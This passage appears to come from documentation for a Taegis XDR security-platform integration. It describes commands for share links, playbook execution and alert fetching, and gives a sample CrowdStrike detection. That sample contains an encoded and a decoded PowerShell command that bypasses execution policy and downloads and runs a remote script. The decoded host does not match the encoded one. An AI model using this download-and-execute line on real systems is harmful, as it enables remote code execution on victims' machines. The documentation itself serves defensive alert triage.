| type | Type of object the ShareLink points to. Possible values are: alertId, connectorId, connectionId, endpointDetails, eventId, investigationId, queryId, playbookTemplateId, playbookInstanceId, playbookExecutionId. | Required |
| tenant_id | Tenant ID. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-create-sharelink id="375d0b2a-f805-43d6-b29c-98d7439e20a3" type=investigationId```

#### Context Example

```json
{
    "TaegisXDR": {
        "ShareLink": {
            "createdTime": "2026-12-15T23:28:12.485773Z",
            "id": "29b655ad-c863-4b8e-a563-bd43a2354ac0",
            "url": "https://ctpx.secureworks.com/share/29b655ad-c863-4b8e-a563-bd43a2354ac0"
        }
    }
}
```

#### Human Readable Output

>### Taegis ShareLink
>
>|createdTime|id|url|
>|---|---|---|
>| 2026-12-15T23:28:12.485773Z | 29b655ad-c863-4b8e-a563-bd43a2354ac0 | [https:<span>//</span>ctpx.secureworks.com/share/29b655ad-c863-4b8e-a563-bd43a2354ac0](https:<span>//</span>ctpx.secureworks.com/share/29b655ad-c863-4b8e-a563-bd43a2354ac0) |

### taegis-execute-playbook

***
Execute a Taegis playbook instance.

#### Base Command

`taegis-execute-playbook`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Playbook instance ID to execute. | Required |
| inputs | JSON object of optional playbook inputs. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-execute-playbook id="UGxheWJvb2tJbnN0YW5jZTowMmU5Yzk4OC0yYzMzLTRiY2QtYWY3Mi1iNGJlMzViMjYyMTM="```

#### Context Example

```json
{
    "TaegisXDR": {
        "Execution": {
            "id": "UGxheWJvb2tFeGVjdXRpb246N2Q3YzUzMDctYjU5Yi00ZmU3LTk4OGYtZjNlNTRlMjgxMmE3",
            "url": "https://ctpx.secureworks.com/automations/playbook-executions/UGxheWJvb2tFeGVjdXRpb246N2Q3YzUzMDctYjU5Yi00ZmU3LTk4OGYtZjNlNTRlMjgxMmE3"
        }
    }
}
```

#### Human Readable Output

>### Taegis Playbook Execution
>
>|id|url|
>|---|---|
>| UGxheWJvb2tFeGVjdXRpb246N2Q3YzUzMDctYjU5Yi00ZmU3LTk4OGYtZjNlNTRlMjgxMmE3 | [https:<span>//</span>ctpx.secureworks.com/automations/playbook-executions/UGxheWJvb2tFeGVjdXRpb246N2Q3YzUzMDctYjU5Yi00ZmU3LTk4OGYtZjNlNTRlMjgxMmE3](https:<span>//</span>ctpx.secureworks.com/automations/playbook-executions/UGxheWJvb2tFeGVjdXRpb246N2Q3YzUzMDctYjU5Yi00ZmU3LTk4OGYtZjNlNTRlMjgxMmE3) |

### taegis-fetch-alerts

***
Fetch alerts by CQL query or by specific alert IDs.

#### Base Command

`taegis-fetch-alerts`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| cql_query | CQL query selecting alerts. Ignored if ids is provided. | Optional |
| limit | Maximum number of alerts to return. | Optional |
| offset | Pagination offset. | Optional |
| ids | Comma-separated specific alert IDs to fetch (e.g. alert://id1,alert://id2). Overrides cql_query. | Optional |

#### Context Output

| **Path** | **Type** | **Description** |
| --- | --- | --- |
| TaegisXDR.Alerts.id | String | The alert ID. |
| TaegisXDR.Alerts.tenant_id | String | The tenant ID. |
| TaegisXDR.Alerts.status | String | The alert status. |
| TaegisXDR.Alerts.suppressed | Boolean | Whether the alert is suppressed. |
| TaegisXDR.Alerts.resolution_reason | String | The alert resolution reason. |
| TaegisXDR.Alerts.metadata.title | String | The alert title. |
| TaegisXDR.Alerts.metadata.description | String | The alert description. |
| TaegisXDR.Alerts.metadata.severity | Number | The alert severity. |
| TaegisXDR.Alerts.metadata.confidence | Number | The alert confidence. |
| TaegisXDR.Alerts.url | String | The URL of the alert in Taegis XDR. |

#### Command example

```!taegis-fetch-alerts cql_query="FROM alert WHERE severity >= 0.6 EARLIEST=-30d" limit=1```

#### Context Example

```json
{
    "TaegisXDR": {
        "Alerts": {
            "attack_technique_ids": [
                "T1071"
            ],
            "entities": {
                "entities": [
                    "authDomainName:SCI",
                    "destIpAddress:203.0.113.1",
                    "domainName:SCI",
                    "fileName:powershell.exe",
                    "hostName:PCUS0201",
                    "hostNameAndHostId:PCUS0201:b54eb552a87346a79f2721f8e1278221",
                    "hostNameAndHostIpAddress:PCUS0201:172.16.23.10",
                    "ipAddress:172.16.23.10",
                    "ipAddress:203.0.113.1",
                    "md5:7353f60b1739074eb17c5f4dddefe239",
                    "processName:powershell.exe",
                    "programMd5:7353f60b1739074eb17c5f4dddefe239",
                    "sensorHostId:b54eb552a87346a79f2721f8e1278221",
                    "sensorId:b54eb552a87346a79f2721f8e1278221",
                    "sensorTenant:00000000000000000000000000000004",
                    "sensorType:ENDPOINT_CROWD_STRIKE",
                    "sha256:de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c",
                    "sourceHostName:PCUS0201",
                    "sourceIpAddress:172.16.23.10",
                    "sourceUserName:amanda.walters",
                    "userName:amanda.walters"
                ],
                "relationships": [
                    {
                        "from_entity": "hostName:PCUS0201",
                        "relationship": "is",
                        "to_entity": "ipAddress:172.16.23.10"
                    },
                    {
                        "from_entity": "hostName:PCUS0201",
                        "relationship": "is",
                        "to_entity": "sensorHostId:b54eb552a87346a79f2721f8e1278221"
                    }
                ]
            },
            "event_ids": [
                {
                    "event_data": {
                        "additional_destination_addresses": [
                            "203.0.113.1",
                            "203.0.113.1",
                            "203.0.113.1",
                            "203.0.113.1",
                            "203.0.113.1",
                            "203.0.113.1",
                            "203.0.113.1",
                            "203.0.113.1",
                            "203.0.113.1"
                        ],
                        "additional_destination_ports": [
                            443,
                            443,
                            443,
                            443,
                            443,
                            443,
                            443,
                            443,
                            443
                        ],
                        "additional_source_addresses": [
                            "172.16.23.10",
                            "172.16.23.10",
                            "172.16.23.10",
                            "172.16.23.10",
                            "172.16.23.10",
                            "172.16.23.10",
                            "172.16.23.10",
                            "172.16.23.10",
                            "172.16.23.10"
                        ],
                        "additional_source_ports": [
                            2463,
                            7141,
                            11780,
                            16336,
                            41438,
                            44420,
                            47454,
                            50431,
                            53325
                        ],
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
                        ],
                        "confidence": "0.700000",
                        "destination_address": "203.0.113.1",
                        "destination_port": 443,
                        "domain_name": "SCI",
                        "enrichSummary": "A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.",
                        "event_time_fidelity": "MILLI",
                        "event_time_usec": "1797376760000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "ingest": {
                            "availability_time_usec": "1797377468000000",
                            "integration_id": [
                                "261e1943-8191-461a-853a-b295d7895574"
                            ],
                            "normalizer_source": "INTERNAL",
                            "product": {
                                "category": [
                                    "ENDPOINT"
                                ],
                                "vendor": "CROWDSTRIKE"
                            },
                            "transport": "S3"
                        },
                        "ingest_time_usec": "1797377473135582",
                        "normalizer": "crowdstrike-normalizer",
                        "ontology": "Application Layer Protocol",
                        "original_data": "{\"Tactic\":\"Command and Control\",\"CustomerIdString\":\"00000000000000000000000000000004\",\"EventType\":\"Event_ExternalApiEvent\",\"ParentProcessId\":\"1214081161547\",\"SourceVendors\":\"CrowdStrike\",\"AggregateId\":\"aggind:b54eb552a87346a79f2721f8e1278221:1009317937674\",\"UTCTimestamp\":\"1797376760\",\"LogonDomain\":\"SCI\",\"FalconHostLink\":\"https://falcon.crowdstrike.com/activity-v2/detections/00000000000000000000000000000004:ind:b54eb552a87346a79f2721f8e1278221:1214134645947-10352-26431760?_cid\\u003dg03000v6rxhuvotfhkfel5qmyc3g4yji\",\"CompositeId\":\"00000000000000000000000000000004:ind:b54eb552a87346a79f2721f8e1278221:1214134645947-10352-26431760\",\"Name\":\"Suspicious Activity\",\"SHA1String\":\"0000000000000000000000000000000000000000\",\"SourceProducts\":\"Falcon Insight\",\"ProcessEndTime\":\"0\",\"PatternId\":\"10352\",\"MitreAttack\":[{\"TacticID\":\"TA0011\",\"Tactic\":\"Command and Control\",\"TechniqueID\":\"T1071\",\"PatternID\":\"10352\",\"Technique\":\"Application Layer Protocol\"}],\"AgentId\":\"b54eb552a87346a79f2721f8e1278221\",\"HasAgenticProcess\":\"false\",\"ParentCommandLine\":\"C:\\\\Windows\\\\Explorer.EXE\",\"ParentImageFilePath\":\"\\\\Device\\\\HarddiskVolume2\\\\Windows\\\\explorer.exe\",\"DataDomains\":\"Endpoint\",\"LocalIPv6\":\"\",\"PatternDispositionFlags\":{\"BootupSafeguardEnabled\":\"false\",\"QuarantineFile\":\"false\",\"QuarantineMachine\":\"false\",\"HandleOperationDowngraded\":\"false\",\"Detect\":\"false\",\"RegistryOperationBlocked\":\"false\",\"KillParent\":\"false\",\"ContainmentFileSystem\":\"false\",\"Indicator\":\"false\",\"FsOperationBlocked\":\"false\",\"OperationBlocked\":\"false\",\"SuspendParent\":\"false\",\"SuspendProcess\":\"false\",\"KillProcess\":\"true\",\"ProcessBlocked\":\"false\",\"BlockingUnsupportedOrDisabled\":\"false\",\"PolicyDisabled\":\"true\",\"KillActionFailed\":\"false\",\"SensorOnly\":\"false\",\"CriticalProcessDisabled\":\"false\",\"KillSubProcess\":\"false\",\"Rooting\":\"false\",\"InddetMask\":\"false\"},\"Hostname\":\"PCUS0201\",\"PatternDispositionDescription\":\"Detection, process would have been killed if related prevention policy setting was enabled.\",\"PlatformName\":\"Windows\",\"Nonce\":\"-4271153361294668106\",\"Objective\":\"Contact Controlled Systems\",\"ProcessStartTime\":\"1722864899\",\"Technique\":\"Application Layer Protocol\",\"cid\":\"00000000000000000000000000000004\",\"eid\":\"118\",\"Description\":\"A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.\",\"FileName\":\"powershell.exe\",\"ParentImageFileName\":\"explorer.exe\",\"LocalIP\":\"172.16.23.10\",\"PlatformId\":\"0\",\"timestamp\":\"2026-12-15T23:19:20Z\",\"FilePath\":\"\\\\Device\\\\HarddiskVolume2\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe\",\"UserName\":\"amanda.walters\",\"MD5String\":\"7353f60b1739074eb17c5f4dddefe239\",\"SeverityName\":\"High\",\"RiskScore\":\"64\",\"Severity\":\"70\",\"CloudIndicator\":\"false\",\"PatternDispositionValue\":\"272\",\"ExternalApiType\":\"Event_EppDetectionSummaryEvent\",\"SHA256String\":\"de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c\",\"NetworkAccesses\":[{\"AccessTimestamp\":\"1774049367\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"62481\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1774135762\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"2463\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1774222141\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"7141\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1774308578\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"11780\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1774394984\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"16336\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1781195803\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"41438\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1781282238\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"44420\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1781368625\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"47454\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1781455028\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"50431\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1781541411\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"53325\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"}],\"CommandLine\":\"\\\"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe\\\" -ep bypass -enc SQBFAFgAIAAoACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAyADAALgA0ADIALgA5ADYALgA0ADkAOgA4ADAALwBwAHMAcgB1AG4AMgAuAHQAeAB0ACcAKQApAA\\u003d\\u003d\",\"Type\":\"ldt\",\"MACAddress\":\"06-3f-3f-ba-4c-c7\",\"AgentIdString\":\"b54eb552a87346a79f2721f8e1278221\",\"ProcessId\":\"1214134645947\"}",
                        "protocol": 6,
                        "provider": "Falcon",
                        "resource_id": "event://priv:scwx.thirdpartyalert:96072:1797376760000:61938090-a4f2-56e8-91d0-02f5766437a9",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_event_id": "aggind:b54eb552a87346a79f2721f8e1278221:1009317937674",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "severity": "HIGH",
                        "source_address": "172.16.23.10",
                        "source_host": {
                            "name": "PCUS0201",
                            "original_name": "PCUS0201"
                        },
                        "source_host_name": "PCUS0201",
                        "source_material": [
                            "https://falcon.crowdstrike.com/activity-v2/detections/00000000000000000000000000000004:ind:b54eb552a87346a79f2721f8e1278221:1214134645947-10352-26431760?_cid=g03000v6rxhuvotfhkfel5qmyc3g4yji"
                        ],
                        "source_port": 62481,
                        "source_user_name": "amanda.walters",
                        "source_users": [
                            {
                                "name": "amanda.walters",
                                "original_name": "amanda.walters"
                            }
                        ],
                        "summary": "A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.",
                        "tactic_ids": [
                            "TA0011"
                        ],
                        "technique_ids": [
                            "T1071"
                        ],
                        "tenant_id": "96072",
                        "title": "A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.",
                        "user_principal_name": "amanda.walters",
                        "user_principal_names": [
                            {
                                "name": "amanda.walters",
                                "original_name": "amanda.walters"
                            }
                        ],
                        "vendor": "CrowdStrike",
                        "vendor_severity": "70",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.thirdpartyalert:96072:1797376760000:61938090-a4f2-56e8-91d0-02f5766437a9"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688",
                            "alert://priv:event-filter:96072:1797377774813:4ca2520a-a856-53f5-b605-f14cc30af7b0"
                        ],
                        "commandline": "\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -ep bypass -enc SQBFAFgAIAAoACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAyADAALgA0ADIALgA5ADYALgA0ADkAOgA4ADAALwBwAHMAcgB1AG4AMgAuAHQAeAB0ACcAKQApAA==",
                        "commandline_decoded": "\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -ep bypass -enc IEX ((New-Object Net.WebClient).DownloadString('http://203.0.113.1:80/psrun2.txt'))",
                        "commandline_decoder": [
                            "Parsed Powershell encodedCommandDecoder"
                        ],
                        "enrichSummary": "\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -ep bypass -enc SQBFAFgAIAAoACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAyADAALgA0ADIALgA5ADYALgA0ADkAOgA4",
                        "event_time_fidelity": "MILLI",
                        "event_time_usec": "1722864899000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "image_path": "\\Device\\HarddiskVolume2\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\\powershell.exe",
                        "ingest": {
                            "availability_time_usec": "1797377468000000",
                            "integration_id": [
                                "261e1943-8191-461a-853a-b295d7895574"
                            ],
                            "normalizer_source": "INTERNAL",
                            "product": {
                                "category": [
                                    "ENDPOINT"
                                ],
                                "vendor": "CROWDSTRIKE"
                            },
                            "transport": "S3"
                        },
                        "ingest_time_usec": "1797377473135597",
                        "normalizer": "crowdstrike-normalizer",
                        "original_data": "{\"Tactic\":\"Command and Control\",\"CustomerIdString\":\"00000000000000000000000000000004\",\"EventType\":\"Event_ExternalApiEvent\",\"ParentProcessId\":\"1214081161547\",\"SourceVendors\":\"CrowdStrike\",\"AggregateId\":\"aggind:b54eb552a87346a79f2721f8e1278221:1009317937674\",\"UTCTimestamp\":\"1797376760\",\"LogonDomain\":\"SCI\",\"FalconHostLink\":\"https://falcon.crowdstrike.com/activity-v2/detections/00000000000000000000000000000004:ind:b54eb552a87346a79f2721f8e1278221:1214134645947-10352-26431760?_cid\\u003dg03000v6rxhuvotfhkfel5qmyc3g4yji\",\"CompositeId\":\"00000000000000000000000000000004:ind:b54eb552a87346a79f2721f8e1278221:1214134645947-10352-26431760\",\"Name\":\"Suspicious Activity\",\"SHA1String\":\"0000000000000000000000000000000000000000\",\"SourceProducts\":\"Falcon Insight\",\"ProcessEndTime\":\"0\",\"PatternId\":\"10352\",\"MitreAttack\":[{\"TacticID\":\"TA0011\",\"Tactic\":\"Command and Control\",\"TechniqueID\":\"T1071\",\"PatternID\":\"10352\",\"Technique\":\"Application Layer Protocol\"}],\"AgentId\":\"b54eb552a87346a79f2721f8e1278221\",\"HasAgenticProcess\":\"false\",\"ParentCommandLine\":\"C:\\\\Windows\\\\Explorer.EXE\",\"ParentImageFilePath\":\"\\\\Device\\\\HarddiskVolume2\\\\Windows\\\\explorer.exe\",\"DataDomains\":\"Endpoint\",\"LocalIPv6\":\"\",\"PatternDispositionFlags\":{\"BootupSafeguardEnabled\":\"false\",\"QuarantineFile\":\"false\",\"QuarantineMachine\":\"false\",\"HandleOperationDowngraded\":\"false\",\"Detect\":\"false\",\"RegistryOperationBlocked\":\"false\",\"KillParent\":\"false\",\"ContainmentFileSystem\":\"false\",\"Indicator\":\"false\",\"FsOperationBlocked\":\"false\",\"OperationBlocked\":\"false\",\"SuspendParent\":\"false\",\"SuspendProcess\":\"false\",\"KillProcess\":\"true\",\"ProcessBlocked\":\"false\",\"BlockingUnsupportedOrDisabled\":\"false\",\"PolicyDisabled\":\"true\",\"KillActionFailed\":\"false\",\"SensorOnly\":\"false\",\"CriticalProcessDisabled\":\"false\",\"KillSubProcess\":\"false\",\"Rooting\":\"false\",\"InddetMask\":\"false\"},\"Hostname\":\"PCUS0201\",\"PatternDispositionDescription\":\"Detection, process would have been killed if related prevention policy setting was enabled.\",\"PlatformName\":\"Windows\",\"Nonce\":\"-4271153361294668106\",\"Objective\":\"Contact Controlled Systems\",\"ProcessStartTime\":\"1722864899\",\"Technique\":\"Application Layer Protocol\",\"cid\":\"00000000000000000000000000000004\",\"eid\":\"118\",\"Description\":\"A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.\",\"FileName\":\"powershell.exe\",\"ParentImageFileName\":\"explorer.exe\",\"LocalIP\":\"172.16.23.10\",\"PlatformId\":\"0\",\"timestamp\":\"2026-12-15T23:19:20Z\",\"FilePath\":\"\\\\Device\\\\HarddiskVolume2\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe\",\"UserName\":\"amanda.walters\",\"MD5String\":\"7353f60b1739074eb17c5f4dddefe239\",\"SeverityName\":\"High\",\"RiskScore\":\"64\",\"Severity\":\"70\",\"CloudIndicator\":\"false\",\"PatternDispositionValue\":\"272\",\"ExternalApiType\":\"Event_EppDetectionSummaryEvent\",\"SHA256String\":\"de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c\",\"NetworkAccesses\":[{\"AccessTimestamp\":\"1774049367\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"62481\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1774135762\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"2463\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1774222141\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"7141\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1774308578\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"11780\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1774394984\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"16336\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1781195803\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"41438\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1781282238\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"44420\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1781368625\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"47454\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1781455028\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"50431\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"},{\"AccessTimestamp\":\"1781541411\",\"RemoteAddress\":\"203.0.113.1\",\"LocalAddress\":\"172.16.23.10\",\"LocalPort\":\"53325\",\"RemotePort\":\"443\",\"IsIPV6\":\"false\",\"Protocol\":\"TCP\",\"AccessType\":\"0\"}],\"CommandLine\":\"\\\"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe\\\" -ep bypass -enc SQBFAFgAIAAoACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAyADAALgA0ADIALgA5ADYALgA0ADkAOgA4ADAALwBwAHMAcgB1AG4AMgAuAHQAeAB0ACcAKQApAA\\u003d\\u003d\",\"Type\":\"ldt\",\"MACAddress\":\"06-3f-3f-ba-4c-c7\",\"AgentIdString\":\"b54eb552a87346a79f2721f8e1278221\",\"ProcessId\":\"1214134645947\"}",
                        "parent_image_path": "\\Device\\HarddiskVolume2\\Windows\\explorer.exe",
                        "parent_process_correlation_id": "b54eb552a87346a79f2721f8e1278221:1214081161547",
                        "parent_process_id": "1214081161547",
                        "process_correlation_id": "b54eb552a87346a79f2721f8e1278221:1214134645947",
                        "process_create_time_usec": "1722864899000000",
                        "process_id": "1214134645947",
                        "process_timewindow": "1722864899",
                        "program_hash": {
                            "md5": "7353f60b1739074eb17c5f4dddefe239",
                            "sha256": "de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c"
                        },
                        "resource_id": "event://priv:scwx.process:96072:1797377473000:7ce10dcc-5d69-58c1-9054-b40ad20f7acd",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_event_id": "aggind:b54eb552a87346a79f2721f8e1278221:1009317937674",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "tenant_id": "96072",
                        "user": {
                            "name": "amanda.walters",
                            "original_name": "amanda.walters"
                        },
                        "username": "amanda.walters",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.process:96072:1797377473000:7ce10dcc-5d69-58c1-9054-b40ad20f7acd"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
                        ],
                        "destination_address": "203.0.113.1",
                        "destination_port": 443,
                        "enrichSummary": "Netflow 172.16.23.10:2463.0 - 203.0.113.1:443.0 TCP",
                        "event_time_fidelity": "SECOND",
                        "event_time_usec": "1774135762000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "ingest_time_usec": "1797377473134934",
                        "normalizer": "crowdstrike-normalizer",
                        "processCorrelationID": {
                            "pid": "1214134645947",
                            "timewindow": "0"
                        },
                        "protocol": 6,
                        "resource_id": "event://priv:scwx.netflow:96072:1797377473000:2b43002a-a1ba-5450-a27f-fe2bd775aed4",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "source_address": "172.16.23.10",
                        "source_port": 2463,
                        "tenant_id": "96072",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.netflow:96072:1797377473000:2b43002a-a1ba-5450-a27f-fe2bd775aed4"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
                        ],
                        "destination_address": "203.0.113.1",
                        "destination_port": 443,
                        "enrichSummary": "Netflow 172.16.23.10:7141.0 - 203.0.113.1:443.0 TCP",
                        "event_time_fidelity": "SECOND",
                        "event_time_usec": "1774222141000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "ingest_time_usec": "1797377473134953",
                        "normalizer": "crowdstrike-normalizer",
                        "processCorrelationID": {
                            "pid": "1214134645947",
                            "timewindow": "0"
                        },
                        "protocol": 6,
                        "resource_id": "event://priv:scwx.netflow:96072:1797377473000:37eb1cd7-d536-51ee-8fec-2c78696a2e77",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "source_address": "172.16.23.10",
                        "source_port": 7141,
                        "tenant_id": "96072",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.netflow:96072:1797377473000:37eb1cd7-d536-51ee-8fec-2c78696a2e77"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
                        ],
                        "destination_address": "203.0.113.1",
                        "destination_port": 443,
                        "enrichSummary": "Netflow 172.16.23.10:41438.0 - 203.0.113.1:443.0 TCP",
                        "event_time_fidelity": "SECOND",
                        "event_time_usec": "1781195803000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "ingest_time_usec": "1797377473135012",
